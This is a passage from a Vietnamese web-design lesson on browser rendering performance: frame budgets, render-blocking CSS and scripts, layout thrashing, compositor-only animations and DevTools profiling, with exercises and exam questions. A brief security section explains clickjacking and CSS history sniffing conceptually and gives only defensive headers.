<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng <code>transform</code> "chiếm chỗ" như thuộc tính layout.</strong> <code>transform: translateX(200px)</code> chỉ dời hình vẽ của hộp; chỗ cũ của nó trong layout VẪN GIỮ, các hộp xung quanh không bị đẩy. Đó là lý do nó rẻ, và cũng là lý do bạn không dùng nó để "mở rộng" một khối đẩy nội dung bên dưới xuống (việc đó cần layout, ví dụ accordion — chấp nhận tốn hơn).</p></div>

<h3>Một khung hình dài bao lâu? Ngân sách 16,67 ms</h3>
<p>Màn hình làm mới (refresh) nhiều lần mỗi giây, ví dụ 60 lần (60 Hz). Mỗi lần trình duyệt muốn có một <strong>khung hình (frame)</strong> mới. Nếu một khung hình xong chậm, người dùng thấy <strong>giật (jank)</strong>. Phép chia đơn giản cho "ngân sách thời gian":</p>
<pre><code class="language-javascript">for (const hz of [30, 60, 90, 120, 144]) {
  console.log(hz + ' khung/giây =&gt; mỗi khung có ' + (1000 / hz).toFixed(2) + ' ms');
}
const tonMoiKhung = 40;   // giả sử JS nặng + layout mất 40 ms
console.log('tối đa ' + Math.floor(1000 / tonMoiKhung) + ' khung/giây');</code></pre>
<div class="out"> 30 khung/giay  =&gt;  moi khung co 33.33 ms
 60 khung/giay  =&gt;  moi khung co 16.67 ms
 90 khung/giay  =&gt;  moi khung co 11.11 ms
120 khung/giay  =&gt;  moi khung co 8.33 ms
144 khung/giay  =&gt;  moi khung co 6.94 ms
Neu moi khung ton 40 ms =&gt; toi da 25 khung/giay (giat)</div>
<p>Ở 60 Hz bạn có chưa tới 17 ms cho <em>toàn bộ</em> công việc của một khung — và JavaScript của bạn chỉ là một phần trong đó, vì trình duyệt còn phải style, layout, paint, composite. Một khung hình, theo thứ tự (khớp cách đặc tả HTML mô tả bước "cập nhật hiển thị"):</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Sự kiện + JS</span><span class="lz-d">Click, cuộn, timer… handler của bạn chạy trên main thread.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">requestAnimationFrame</span><span class="lz-d">Các callback hoạt hình chạy ngay trước khi vẽ khung này.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Style + Layout</span><span class="lz-d">Tính kiểu và hình học nếu có gì "dơ".</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Paint</span><span class="lz-d">Vẽ lại các vùng cần vẽ.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Composite</span><span class="lz-d">Ghép lớp và hiện lên màn hình.</span></div>
</div>
<p>Hệ quả: nếu JavaScript của bạn chạy 200 ms liền, <strong>không bước nào phía sau chạy được</strong> — trang đứng hình, click không phản hồi (đây cũng là thứ chỉ số INP — Interaction to Next Paint, đo độ trễ từ lúc người dùng bấm tới lúc thấy phản hồi trên màn hình — ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">bài A.4</a> đo). Chỉ phần việc nằm hoàn toàn ở compositor (transform/opacity) mới còn chạy được trong lúc đó.</p>

<h3>CSS và JavaScript có thể chặn render: vì sao trang trắng?</h3>
<p>Ba quy tắc, nhớ như ba biển báo:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">CSS chặn render (render-blocking)</div><div class="lz-nsub">Trình duyệt không vẽ gì cho tới khi các stylesheet "chặn" đã tải xong và thành CSSOM — để tránh hiện trang chưa có kiểu rồi nhảy sang có kiểu. Mọi <code>&lt;link rel="stylesheet"&gt;</code> đều chặn, trừ khi có <code>media</code> không khớp màn hình hiện tại (ví dụ <code>media="print"</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">JS chặn parser (parser-blocking)</div><div class="lz-nsub">Gặp <code>&lt;script&gt;</code> thường (không <code>defer/async</code>, không <code>type="module"</code>), parser DỪNG: tải (nếu có src) và chạy script xong mới parse tiếp. Lý do: script có thể sửa DOM đang dựng (ví dụ <code>document.write</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">CSS cũng chặn JS đứng sau nó</div><div class="lz-nsub">Script chạy sau một stylesheet chưa tải xong sẽ phải đợi, vì script có thể hỏi kiểu của phần tử (ví dụ <code>getComputedStyle</code>) và câu trả lời phải đúng.</div></div></div>
</div>
<p>Các cách nạp script, nhìn từ góc "có chặn parser không":</p>
<table>
<thead><tr><th>Cách viết</th><th>Tải</th><th>Chạy khi nào</th><th>Thứ tự</th></tr></thead>
<tbody>
<tr><td><code>&lt;script src&gt;</code> thường</td><td>Chặn parser</td><td>Ngay khi tải xong, giữa lúc parse</td><td>Theo thứ tự viết</td></tr>
<tr><td><code>&lt;script defer src&gt;</code></td><td>Song song với parse</td><td>Sau khi parse xong, trước <code>DOMContentLoaded</code></td><td>Theo thứ tự viết</td></tr>
<tr><td><code>&lt;script async src&gt;</code></td><td>Song song với parse</td><td>Ngay khi tải xong (có thể chen giữa parse)</td><td>KHÔNG đảm bảo</td></tr>
<tr><td><code>&lt;script type="module"&gt;</code></td><td>Song song với parse</td><td>Mặc định như <code>defer</code></td><td>Theo thứ tự viết</td></tr>
</tbody>
</table>
<p>Dạng khuyên dùng cho trang bình thường (script của bạn thao tác DOM): đặt trong <code>&lt;head&gt;</code> với <code>defer</code> — tải sớm mà không chặn:</p>
<pre><code class="language-html">&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;Trang của tôi&lt;/title&gt;
  &lt;link rel="stylesheet" href="style.css"&gt;             &lt;!-- cần để vẽ: chấp nhận chặn --&gt;
  &lt;link rel="stylesheet" href="in.css" media="print"&gt;  &lt;!-- không chặn màn hình --&gt;
  &lt;script defer src="app.js"&gt;&lt;/script&gt;                 &lt;!-- tải song song, chạy sau parse --&gt;
&lt;/head&gt;</code></pre>
<p>Trình duyệt còn có một "người nhìn trước" gọi là <strong>preload scanner</strong>: trong lúc parser bị chặn bởi một script, nó đọc lướt phần HTML phía sau để bắt đầu tải sớm ảnh, CSS, script sẽ cần. Nhờ vậy một script chặn không làm toàn bộ việc tải ngưng lại, nhưng việc DỰNG DOM thì vẫn đứng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — <code>defer</code> không có tác dụng với script nội tuyến.</strong> <code>&lt;script defer&gt;…mã…&lt;/script&gt;</code> không có <code>src</code> thì <code>defer</code> bị bỏ qua, mã vẫn chạy ngay giữa lúc parse. (Script <code>type="module"</code> thì dù nội tuyến cũng được hoãn.) Muốn hoãn mã của mình: tách ra tệp <code>.js</code> rồi dùng <code>defer src</code>, hoặc bọc trong sự kiện <code>DOMContentLoaded</code>.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — <code>@import</code> trong CSS làm chuỗi tải kéo dài.</strong> Với <code>@import url(b.css)</code> trình duyệt chỉ biết cần <code>b.css</code> sau khi đã tải và đọc xong tệp chứa nó; hai tệp tải nối đuôi nhau thay vì song song. Dùng hai thẻ <code>&lt;link&gt;</code> riêng (hoặc gộp tệp) thì trình duyệt thấy cả hai ngay.</p></div>

<h3>Reflow dây chuyền: "layout thrashing" — đọc và ghi xen kẽ</h3>
<p>Bình thường, khi bạn đổi style, trình duyệt <strong>gom lại và layout một lần</strong> trước khung hình tiếp theo. Nhưng nếu giữa chừng JavaScript <em>hỏi</em> một giá trị hình học (ví dụ <code>el.offsetWidth</code>, <code>el.offsetHeight</code>, <code>el.getBoundingClientRect()</code>, <code>el.clientHeight</code>, <code>el.scrollTop</code>, hoặc <code>getComputedStyle(el)</code> với thuộc tính hình học), trình duyệt buộc phải layout NGAY để trả lời đúng. Đây là <strong>forced synchronous layout</strong> (layout đồng bộ bị ép). Làm nó trong vòng lặp, xen kẽ ghi–đọc–ghi–đọc, gọi là <strong>layout thrashing</strong> (đập liên hồi).</p>
<p>Đây là phiên bản mô hình hoá: trang giả có cờ "dơ"; ghi làm dơ; đọc lúc dơ phải layout ngay. Đếm số lần layout của hai cách viết với 100 phần tử:</p>
<pre><code class="language-javascript">// SAI: xen kẽ đọc-ghi
for (let i = 0; i &lt; N; i++) { const w = bad.read(i); bad.write(i, w + 10); }

// ĐÚNG: gom đọc trước, ghi sau
const widths = [];
for (let i = 0; i &lt; N; i++) widths.push(good.read(i));
for (let i = 0; i &lt; N; i++) good.write(i, widths[i] + 10);</code></pre>
<div class="out">So phan tu: 100
Xen ke doc-ghi : so lan layout = 100
Gom doc, roi ghi: so lan layout = 1
Ket qua cuoi giong nhau: true</div>
<p>Kết quả cuối giống nhau, nhưng số lần layout là 100 so với 1. Mô hình này chỉ <em>đếm</em>, không đo thời gian; ở phần "Chạy thử từng bước" bạn sẽ đo thật trên trình duyệt. Cách chữa luôn là: <strong>đọc hết trước, ghi hết sau</strong>; hoặc dùng <code>requestAnimationFrame</code> để ghi ngay đầu khung hình; hoặc dựng sẵn cả đoạn DOM trong một <code>DocumentFragment</code> hay một chuỗi rồi chèn một lần.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — vòng lặp thêm phần tử vào danh sách và đọc chiều cao mỗi lượt.</strong> Mỗi lần <code>append</code> làm "dơ" layout, mỗi lần đọc <code>offsetHeight</code> ép layout lại: n phần tử thành n lần layout. Đừng đo trong vòng lặp; chèn xong cả danh sách rồi đọc một lần.</p></div>

<h3>Vì sao animate <code>transform</code> và <code>opacity</code> mà không animate <code>left/top/width</code>?</h3>
<p>Ghép mọi thứ ở trên lại:</p>
<ul>
<li>Animate <code>left</code>: <strong>mỗi khung hình</strong> trình duyệt phải style → <strong>layout</strong> → paint → composite, phần lớn trên main thread. Nếu main thread bận chỗ khác, animation đứng.</li>
<li>Animate <code>transform</code> hoặc <code>opacity</code>: hộp được vẽ MỘT lần vào lớp riêng; mỗi khung hình chỉ cần compositor đổi vị trí / độ mờ của lớp đó. Không layout, không paint lại, và (trên Chrome/Edge, với CSS animation/transition) có thể tiếp tục chạy ngay cả khi main thread đang bận.</li>
</ul>
<pre><code class="language-css">/* CHẬM: animate thuộc tính layout */
.menu { position: absolute; left: -260px; transition: left .3s; }
.menu.open { left: 0; }

/* NHANH: animate transform (chỉ composite) */
.menu { position: fixed; left: 0; transform: translateX(-260px); transition: transform .3s; }
.menu.open { transform: translateX(0); }

/* Người dùng bật "giảm chuyển động" thì tôn trọng */
@media (prefers-reduced-motion: reduce) { .menu { transition: none; } }</code></pre>
<table>
<thead><tr><th>Bạn muốn…</th><th>Đừng animate</th><th>Hãy animate</th></tr></thead>
<tbody>
<tr><td>Dời một phần tử</td><td><code>left</code>, <code>top</code>, <code>margin</code></td><td><code>transform: translate(x, y)</code></td></tr>
<tr><td>Phóng to / thu nhỏ khi hover</td><td><code>width</code>, <code>height</code>, <code>font-size</code></td><td><code>transform: scale(1.05)</code></td></tr>
<tr><td>Hiện / ẩn mờ dần</td><td><code>height</code> về 0, <code>display</code> (không animate được)</td><td><code>opacity</code></td></tr>
<tr><td>Đổi màu khi hover</td><td>—</td><td><code>background-color</code>, <code>color</code> (chỉ tốn paint, vẫn chấp nhận được)</td></tr>
</tbody>
</table>
<p>Có thể gợi ý trước cho trình duyệt bằng <code>will-change: transform</code> ("sắp animate cái này, hãy tạo lớp trước"). Nhưng <strong>mỗi lớp tốn bộ nhớ</strong> (nhất là GPU), nên chỉ đặt cho phần tử thật sự sắp animate rồi gỡ đi khi xong — đặt tràn lan trên mọi phần tử là phản tác dụng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "dùng transform là hết giật".</strong> Nếu bạn animate <code>transform</code> nhưng trong cùng handler lại đọc <code>offsetWidth</code> hay đổi <code>width</code>, bạn đã kéo layout về lại. Và một animation chạy bằng JavaScript (đổi <code>style.transform</code> mỗi khung bằng <code>setInterval</code>) vẫn phụ thuộc main thread; hãy ưu tiên CSS transition/animation hoặc <code>requestAnimationFrame</code>.</p></div>
<p>Phần nền về <code>transition</code>, <code>@keyframes</code> bạn đã học ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">bài 2.9</a> (và <a href="/courses/web-foundations/learn?lessonSlug=wf-12-2-transition-animation">web-foundations bài 12.2</a>); bài này cho bạn lý do đứng sau lời khuyên.</p>

<h3>Góc kẻ xấu: "nhìn thấy" không có nghĩa là "an toàn"</h3>
<ul>
<li><strong>Clickjacking (giật click) — một kiểu tấn công kinh điển; OWASP dẫn bài báo của Robert Hansen định nghĩa thuật ngữ này.</strong> Kẻ xấu nhúng trang thật của bạn (ví dụ trang chuyển tiền) trong một <code>&lt;iframe&gt;</code> trong suốt <code>opacity: 0</code> phủ lên một nút "Nhận quà" giả. Người dùng tưởng bấm nút quà nhưng thực ra bấm nút trên iframe vô hình — đúng như bảng ở trên: <code>opacity: 0</code> vẫn nhận click. <strong>Phòng:</strong> server gửi header chặn bị nhúng, ví dụ <code>Content-Security-Policy: frame-ancestors 'self'</code> (hoặc header cũ hơn <code>X-Frame-Options: DENY</code>).</li>
<li><strong>Ẩn bằng CSS không phải giấu bí mật.</strong> Nội dung <code>display: none</code> vẫn nằm trong HTML gửi tới máy mọi người; ai mở DevTools/View Source cũng đọc được. Đừng để khoá API, nội dung trả phí hay "chỉ admin được xem" ở phía trình duyệt rồi dùng CSS/JS để giấu — phải kiểm quyền ở server.</li>
<li><strong>Lịch sử duyệt web bị đoán qua CSS (năm 2010).</strong> Trước đây một trang web có thể tạo link tới nhiều địa chỉ rồi hỏi kiểu của chúng (<code>:visited</code> tô màu khác) bằng <code>getComputedStyle</code> để biết bạn từng vào trang nào. Ngày 31/3/2010 Mozilla công bố cách chặn trên blog bảo mật của họ: khi trang hỏi kiểu của một link, Firefox trả giá trị của link "chưa thăm", và link đã thăm chỉ được khác link chưa thăm về màu sắc; các trình duyệt khác cũng siết lại. Bài học cho dev: kiểu dáng và bố cục là thứ trang web đọc lại được, nên trình duyệt phải giới hạn cái gì được tiết lộ.</li>
</ul>
<pre><code class="language-http">Content-Security-Policy: frame-ancestors 'self'
X-Frame-Options: DENY</code></pre>

<h3>DevTools Performance nhập môn: nhìn dây chuyền bằng mắt</h3>
<p>Mục tiêu: thay "cảm giác trang chậm" bằng bằng chứng. Giao diện DevTools đổi theo phiên bản Chrome nên tên nút có thể lệch đôi chút — hãy tìm nút có ý nghĩa tương tự.</p>
<ol>
<li>Mở trang, nhấn <code>F12</code> (hoặc Ctrl+Shift+I / Cmd+Opt+I), chọn tab <strong>Performance</strong>.</li>
<li>Bấm vòng tròn <strong>Record</strong> (ghi), thao tác (cuộn, hover, mở menu) vài giây, bấm <strong>Stop</strong>. Hoặc dùng nút tải lại-và-ghi để xem cả quá trình tải trang.</li>
<li>Nhìn đường <strong>Main</strong> (luồng chính): các khối màu là việc trình duyệt làm. Màu quen thuộc: <strong>vàng = Scripting</strong> (JS), <strong>tím = Rendering</strong> (style, layout), <strong>xanh lá = Painting</strong> (paint, composite). Màu có thể đổi nhẹ tuỳ phiên bản.</li>
<li>Bấm một khối <code>Layout</code> hoặc <code>Recalculate Style</code> để xem chi tiết (dùng bao lâu). Nếu có dấu cảnh báo kiểu "Forced reflow", đó là layout bị ép như phần thrashing.</li>
<li>Xem đường <strong>Frames</strong>: khung hình bị rớt thường được đánh dấu khác màu. Tab <strong>Summary</strong> ở dưới cho biểu đồ tròn Loading / Scripting / Rendering / Painting / System / Idle: bạn đang tốn thời gian ở đâu.</li>
<li>Nút <strong>CPU throttling</strong> (giả lập CPU chậm hơn, chọn "4x slowdown") giúp thấy vấn đề mà máy mạnh của bạn che đi.</li>
</ol>
<p>Cộng thêm bảng công cụ <strong>Rendering</strong> (mở bằng Ctrl+Shift+P / Cmd+Shift+P, gõ "Show Rendering"): bật <strong>Paint flashing</strong> (vùng nào vừa vẽ lại sẽ nháy xanh), <strong>Layout Shift Regions</strong> (vùng bị xê dịch bố cục), <strong>Layer borders</strong> (viền các lớp), <strong>Frame Rendering Stats</strong> (đồng hồ FPS — khung hình mỗi giây).</p>
<div class="callout ok">Phân vai gọn: Performance cho biết <em>có</em> vấn đề và <em>ở bước nào</em>; Rendering panel cho bạn <em>nhìn</em> chỗ nào bị vẽ lại; Lighthouse (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-5-thu-nghiem-kiem-tra">bài 4.5</a>) cho điểm tổng. Dùng cả ba, đừng chỉ dựa vào một.</div>

<h3>Chạy thử từng bước: tự mắt thấy cả dây chuyền</h3>
<p>Tạo thư mục <code>bai-a2</code>, chép các tệp mẫu (hoặc tự gõ lại các đoạn dưới) từ thư mục <code>chay/wed201c-d7-2-trinh-duyet-ve/</code>. Dùng Chrome hoặc Edge, mở bằng Live Server (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">bài 1.5</a>) hoặc nhấp đúp tệp.</p>

<p><strong>Bước 1 — Ba cách "ẩn" (render tree).</strong> Mở <code>01-render-tree.html</code>. Mã chính:</p>
<pre><code class="language-css">#a { display: none; }        /* hộp A */
#b { visibility: hidden; }   /* hộp B */
#c { opacity: 0; }           /* hộp C */</code></pre>
<p>Bạn thấy: A không chiếm chỗ nào (hàng của nó chỉ còn nhãn chữ), B và C đều chừa khoảng trống; chỉ hộp D nhìn thấy. Bấm chuột vào đúng chỗ trống của từng hộp: dòng nhật ký báo "nhận được ở hộp C" cho C, còn ở chỗ của B báo "KHÔNG phải hộp nào". Trong DevTools tab Elements, rê chuột lên <code>div#c</code>: khung xanh nổi trên trang ở chỗ trống (hộp vẫn tồn tại); rê lên <code>div#a</code>: không có khung nào (không có hộp).</p>

<p><strong>Bước 2 — Script chặn parser.</strong> Mở <code>02-script-blocks.html</code>. Trong <code>&lt;body&gt;</code> có script thường nằm GIỮA đoạn 2 và đoạn 3:</p>
<pre><code class="language-javascript">document.getElementById('kq').textContent =
  'Số thẻ &lt;p&gt; thấy được lúc này: ' + document.querySelectorAll('p').length;
// ... cùng với document.readyState, và hỏi đã thấy #cuoi chưa</code></pre>
<p>Kết quả trên trang (đã kiểm bằng Chrome): <em>thấy 2 thẻ p</em>, <code>readyState</code> là <code>loading</code>, và <em>chưa thấy</em> <code>#cuoi</code> — dù trang có 4 thẻ <code>&lt;p&gt;</code>, vì khi script chạy, parser mới đi tới đoạn 2. Rồi mở <code>02b-script-defer.html</code>: cùng nội dung nhưng script tách thành tệp <code>02b-script-defer.js</code> và nạp bằng <code>defer</code> trong <code>&lt;head&gt;</code>:</p>
<pre><code class="language-html">&lt;script defer src="02b-script-defer.js"&gt;&lt;/script&gt;</code></pre>
<p>Kết quả: <em>thấy 4 thẻ p</em>, <code>readyState</code> là <code>interactive</code> (parse đã xong), thấy <code>#cuoi</code>. Điều rút ra, chép vào vở được ngay: script thường chạy khi DOM mới dựng một nửa; <code>defer</code> chạy khi DOM đã đủ.</p>

<p><strong>Bước 3 — <code>left</code> hay <code>transform</code>?</strong> Mở <code>03-animation.html</code>: chấm đỏ chạy bằng <code>left</code> (layout), chấm xanh bằng <code>transform</code> (composite). Mở DevTools → <strong>Rendering</strong> → bật <strong>Paint flashing</strong>, rồi sang Performance, ghi 3 giây và so phần Rendering/Painting. Sau đó bấm nút <em>"Làm kẹt luồng chính 2 giây"</em> (một vòng lặp bận 2 giây trên main thread):</p>
<pre><code class="language-javascript">var t0 = performance.now();
while (performance.now() - t0 &lt; 2000) { /* bận, không làm gì khác được */ }</code></pre>
<p>Trên Chrome/Edge, thường bạn thấy chấm đỏ <strong>đứng khựng</strong> suốt 2 giây còn chấm xanh vẫn trượt tiếp — vì animation <code>transform</code> do compositor lo, không cần main thread. Lưu ý: nếu hệ điều hành của bạn đang bật "giảm chuyển động" (reduce motion) thì cả hai chấm đứng yên (trang mẫu cố ý tôn trọng cài đặt này); hãy tắt cài đặt đó để thử. Trên Firefox/Safari kết quả có thể khác; mục đích là quan sát, không phải kiểm tra đúng/sai.</p>

<p><strong>Bước 4 — Đo layout thrashing thật.</strong> Mở <code>04-thrash.html</code>, bấm lần lượt <em>XEN KẼ</em> và <em>GOM</em>; mỗi lần trang in số mili-giây cho 2000 phần tử:</p>
<pre><code class="language-javascript">// XEN KẼ: ghi rồi đọc ngay =&gt; layout mỗi vòng
for (var i = 0; i &lt; N; i++) {
  var w = items[i].offsetWidth;
  items[i].style.width = (w + 20) + 'px';
}
// GOM: đọc hết, rồi ghi hết
for (var i = 0; i &lt; N; i++) ws.push(items[i].offsetWidth);
for (var j = 0; j &lt; N; j++) items[j].style.width = (ws[j] + 20) + 'px';</code></pre>
<p>Con số phụ thuộc máy, nhưng chiều hướng thì không đổi: khi kiểm bài này trên một máy, kiểu xen kẽ mất hơn 2 giây còn kiểu gom chỉ vài mili-giây (máy bạn sẽ ra số khác). Ghi Performance lúc bấm XEN KẼ và nhìn đường Main: một dải khối <code>Layout</code> dày đặc (có thể kèm cảnh báo forced reflow); với GOM chỉ có một khối.</p>

<p><strong>Bước 5 — Chạy "linter" nhỏ tìm thứ chặn render.</strong> <code>06-trang-xau.html</code> và <code>06-trang-tot.html</code> là hai phiên bản của cùng một trang. Chạy <code>node 06-audit.mjs</code> (Node chạy được vì chỉ đọc chữ HTML, không cần DOM):</p>
<pre><code class="language-javascript">for (const m of html.matchAll(/&lt;script([^&gt;]*)&gt;/gi)) {
  // không src =&gt; nội tuyến; có src mà không defer/async/module =&gt; CHẶN parser
}</code></pre>
<div class="out">== 06-trang-xau.html
  CSS 06-style.css: CHAN render
  CSS 06-in.css: media="print" -&gt; khong chan man hinh
  script 06-app.js: CHAN parser
  script noi tuyen: chay ngay luc parse
  script 06-cuoi.js: CHAN parser
  @import trong &lt;style&gt;: tai noi tiep, nen doi sang &lt;link&gt;
  img 06-banner.svg: THIEU width/height -&gt; de gay xe dich bo cuc
  img 06-avatar.svg: co width/height
== 06-trang-tot.html
  CSS 06-style.css: CHAN render
  CSS 06-in.css: media="print" -&gt; khong chan man hinh
  script 06-app.js: defer: khong chan
  script 06-cuoi.js: defer: khong chan
  img 06-banner.svg: co width/height
  img 06-avatar.svg: co width/height</div>
<p>Trang xấu bị bắt các lỗi: script chặn parser, <code>@import</code>, ảnh thiếu <code>width/height</code>; trang tốt sửa hết. Nhớ rằng đây là regex đọc chữ, chỉ để tập tư duy; việc kiểm thật là của Lighthouse và Performance.</p>

<h3>🎯 Đề thi hay hỏi</h3>
<p>Chủ đề này ít xuất hiện nguyên văn trong TE (đề nặng về cú pháp, đơn vị, box model), nhưng các ý dưới đây tới dưới dạng câu về <code>display/visibility</code>, <code>defer</code>, <code>transition</code>, và giúp bạn giải thích trong PE lẫn phỏng vấn. Các câu sau do bài tự soạn, mô phỏng dạng tình huống.</p>
<ol>
<li><strong>Câu 1.</strong> Chấm tròn phải trượt ngang mượt nhất có thể; nên animate thuộc tính nào? A) <code>left</code> B) <code>margin-left</code> C) <code>transform: translateX()</code> D) <code>width</code>.<br><strong>Đáp án: C.</strong> Chỉ transform (và opacity) xử lý được ở bước composite; A, B, D đều kéo layout. Phương án hấp dẫn nhất là A vì nó "cũng làm chấm dời đi".</li>
<li><strong>Câu 2.</strong> <code>&lt;head&gt;&lt;script src="app.js"&gt;&lt;/script&gt;&lt;/head&gt;</code>, app.js tải mất 3 giây. Hiện tượng gì? A) Trang hiện bình thường, script chạy nền B) Phần thân trang chưa được dựng/hiện cho tới khi script tải và chạy xong C) Chỉ ảnh bị chậm D) Trình duyệt bỏ qua script.<br><strong>Đáp án: B.</strong> Script thường chặn parser. Sửa: <code>defer</code>. A sai vì đó là hành vi của <code>async/defer</code>, không phải mặc định.</li>
<li><strong>Câu 3.</strong> Phần tử nào vẫn chiếm chỗ trong bố cục nhưng không click được? A) <code>display: none</code> B) <code>visibility: hidden</code> C) <code>opacity: 0</code> D) <code>position: static</code>.<br><strong>Đáp án: B.</strong> C vẫn click được (bẫy), A không chiếm chỗ, D chỉ là kiểu định vị mặc định.</li>
<li><strong>Câu 4.</strong> Thay đổi nào có khả năng kích hoạt reflow (layout)? A) <code>color</code> B) <code>background-color</code> C) <code>width</code> D) <code>opacity</code>.<br><strong>Đáp án: C.</strong> A, B chỉ paint; D chỉ composite.</li>
<li><strong>Câu 5.</strong> Render tree được tạo từ gì? A) Chỉ chữ HTML B) DOM kết hợp CSSOM, bỏ phần tử <code>display: none</code> C) Chỉ CSSOM D) DOM, kể cả phần tử <code>display: none</code>.<br><strong>Đáp án: B.</strong> D là bẫy: <code>display: none</code> có trong DOM nhưng không có trong render tree.</li>
</ol>
<p><strong>Dạng PE:</strong> "Nút <em>Đăng ký</em> phóng to nhẹ khi rê chuột vào, các phần tử xung quanh không bị xê dịch". Lời giải đúng hướng:</p>
<pre><code class="language-css">.btn { transition: transform .2s; }
.btn:hover { transform: scale(1.05); }  /* không đổi width/height nên không reflow */</code></pre>
<p>Lỗi mất điểm hay gặp: dùng <code>width/padding</code> trong <code>:hover</code> làm các nút bên cạnh nhảy; quên <code>transition</code> nên nút "giật" sang kích thước mới; đặt <code>will-change</code> khắp nơi. Mẹo loại trừ đáp án trắc nghiệm: gặp chữ "mượt / không giật" nghĩ tới transform/opacity; gặp "chặn / trang trắng" nghĩ tới script thường hoặc CSS chặn render. Ôn cả bản đồ đề ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d6-1-on-te">bài T.1</a>.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><strong>Quy ước review:</strong> nhiều đội ghi sẵn "animation chỉ dùng transform/opacity"; khi review code sẽ bắt <code>top/left/width/height</code> nằm trong <code>transition/@keyframes</code>.</li>
<li><strong>Script:</strong> mặc định <code>defer</code> hoặc <code>type="module"</code>; script bên thứ ba (đo lường, chat) dùng <code>async</code> hoặc nạp trễ. Trong Next.js (framework React mà cuongthai.com dùng), thành phần <code>next/script</code> có thuộc tính <code>strategy</code> (<code>beforeInteractive</code>, <code>afterInteractive</code>, <code>lazyOnload</code>) để chọn thời điểm nạp này. Xem thêm <a href="/courses/nextjs">khoá Next.js</a>.</li>
<li><strong>Ảnh:</strong> luôn khai báo kích thước để trình duyệt chừa chỗ trước khi ảnh tải (<code>next/image</code> yêu cầu khai báo kích thước cũng vì mục đích này). Xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">bài 4.3</a>.</li>
<li><strong>Danh sách rất dài:</strong> không đổ vài nghìn dòng vào DOM; dùng phân trang hoặc "ảo hoá danh sách" (chỉ dựng dòng đang nhìn thấy, ví dụ thư viện react-window).</li>
<li><strong>Đo trước khi tối ưu:</strong> ghi Performance hoặc chạy Lighthouse, sửa đúng chỗ tốn nhất, rồi đo lại. Khi dùng React, nhớ React chỉ giảm số lần sửa DOM; mỗi lần sửa vẫn đi qua dây chuyền của trình duyệt (xem <a href="/courses/react">khoá React</a> và <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">bài A.5</a>).</li>
<li><strong>Muốn học sâu cách đo:</strong> <a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">web-foundations bài 14.4 — Đo hiệu năng</a>.</li>
</ul>
<div class="note-ct">Với một trang như cuongthai.com: khi thêm hiệu ứng cho menu hay thẻ bài, nguyên tắc ở trên là điều đầu tiên cần kiểm; còn ảnh bìa bài học cần có kích thước để dòng chữ bên dưới không nhảy.</div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Từ lúc trình duyệt nhận HTML đến lúc thấy chữ, chuyện gì xảy ra?"</strong> Trả lời ngắn: parse HTML thành DOM, parse CSS thành CSSOM, gộp thành render tree, layout tính vị trí/kích thước, paint tô điểm ảnh, composite ghép lớp. CSS chặn render, script thường chặn parser.</li>
<li><strong>"Reflow khác repaint thế nào? Cái nào đắt hơn?"</strong> Reflow (layout) tính lại hình học; repaint vẽ lại điểm ảnh khi hình học không đổi. Reflow đắt hơn và kéo theo repaint. Ví dụ: đổi <code>width</code> là reflow; đổi <code>background-color</code> chỉ repaint.</li>
<li><strong>"Vì sao animate transform tốt hơn left?"</strong> Transform/opacity chỉ cần composite trên lớp đã vẽ, bỏ qua layout và paint, và có thể chạy trên luồng compositor khi main thread bận; left bắt layout mỗi khung. Thêm một câu về <code>will-change</code> và chi phí bộ nhớ của lớp sẽ gây ấn tượng.</li>
<li><strong>Bonus:</strong> "<code>defer</code> khác <code>async</code>?" — defer chạy theo thứ tự sau khi parse xong; async chạy ngay khi tải xong, không đảm bảo thứ tự.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Mở dự án xuyên suốt của bạn (hoặc <code>06-trang-xau.html</code> nếu chưa có). Chép <code>06-audit.mjs</code> vào cạnh trang, đổi danh sách tệp ở cuối cho đúng tên trang của bạn, chạy bằng Node.</li>
<li>Sửa mọi dòng "CHAN parser" thành <code>defer</code> (tách script nội tuyến ra tệp nếu cần), gỡ <code>@import</code>, thêm <code>width/height</code> cho ảnh. Chạy lại linter.</li>
<li>Tìm một hiệu ứng trong trang của bạn đang animate <code>left/top/width/margin</code>; viết lại bằng <code>transform</code>. Bật Paint flashing và so trước/sau.</li>
<li>Ghi 3 giây Performance khi hiệu ứng chạy; chụp màn hình đường Main (hoặc chép tên các khối bạn thấy) vào ghi chú dự án.</li>
</ol><p><strong>Đạt khi:</strong> linter không còn dòng "CHAN parser" cho script ở <code>&lt;head&gt;</code> và không còn "THIEU width/height"; hiệu ứng của bạn chỉ còn dùng <code>transform</code>/<code>opacity</code>; và bạn nói được một câu vì sao mỗi thay đổi nhanh hơn.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
